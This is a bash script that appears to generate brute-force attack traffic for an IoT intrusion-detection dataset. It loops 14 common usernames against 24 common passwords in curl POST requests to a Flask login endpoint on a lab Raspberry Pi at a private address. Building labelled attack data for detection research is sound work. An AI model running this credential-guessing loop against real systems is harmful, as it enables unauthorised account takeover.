#!/bin/bash
# =============================================================
# Standalone BruteForce_HTTP collection (BruteForce_HTTP class)
# VM -> RPi (192.168.1.215)  — recapture clean in v2 normal (bidirectional) mode.
# Replicates Phase 5 of topup_overnight_vm156.sh: curl POST /api/login,
# JSON body, looping users x passwords, sleep 0.1 throttle.
# Uses the ORIGINAL wordlists from topup_overnight_vm156.sh (14 users x 24 pass).
# Default 90 min (~30k rows). Change DURATION below if needed.
# =============================================================

TARGET="192.168.1.215"
FLASK_PORT="5000"
DURATION=5400                     # seconds (5400 = 90 min)
OUTDIR="/root/iot_attacks/http_bf"
LOG="$OUTDIR/http_bf.log"
mkdir -p "$OUTDIR"

log(){ echo "[$(date '+%Y-%m-%dT%H:%M:%S')] $1" | tee -a "$LOG"; }

# --- wordlists (self-generated so no dependency on old files) ---
USERS="$OUTDIR/users.txt"
PASSWORDS="$OUTDIR/passwords.txt"
cat > "$USERS" <<'ULIST'
admin
root
user
guest
administrator
operator
iot_device
pi
ubuntu
test
service
backup
support
manager
ULIST
cat > "$PASSWORDS" <<'PLIST'
admin
admin123
password
password123
123456
12345678
guest
root
toor
letmein
welcome
monkey
dragon
master
qwerty
abc123
pass
test
1234
default
raspberry
iot2024
sensor2024
operator1
PLIST

log "===== HTTP BRUTE FORCE COLLECTION START (target $TARGET:$FLASK_PORT, ${DURATION}s) ====="
log "users=$(wc -l < "$USERS")  passwords=$(wc -l < "$PASSWORDS")"
END=$(( $(date +%s) + DURATION ))
ITER=0
while [ $(date +%s) -lt $END ]; do
    while IFS= read -r user; do
        while IFS= read -r pass; do
            [ $(date +%s) -ge $END ] && break 3
            curl -s -X POST \
                "http://$TARGET:$FLASK_PORT/api/login" \
                -H "Content-Type: application/json" \
                -d "{\"username\":\"$user\",\"password\":\"$pass\"}" \
                -o /dev/null 2>/dev/null
            ITER=$((ITER + 1))
            sleep 0.1
            if [ $((ITER % 200)) -eq 0 ]; then log "iteration #$ITER"; fi
        done < "$PASSWORDS"
    done < "$USERS"
done
log "===== DONE — $ITER login attempts ====="
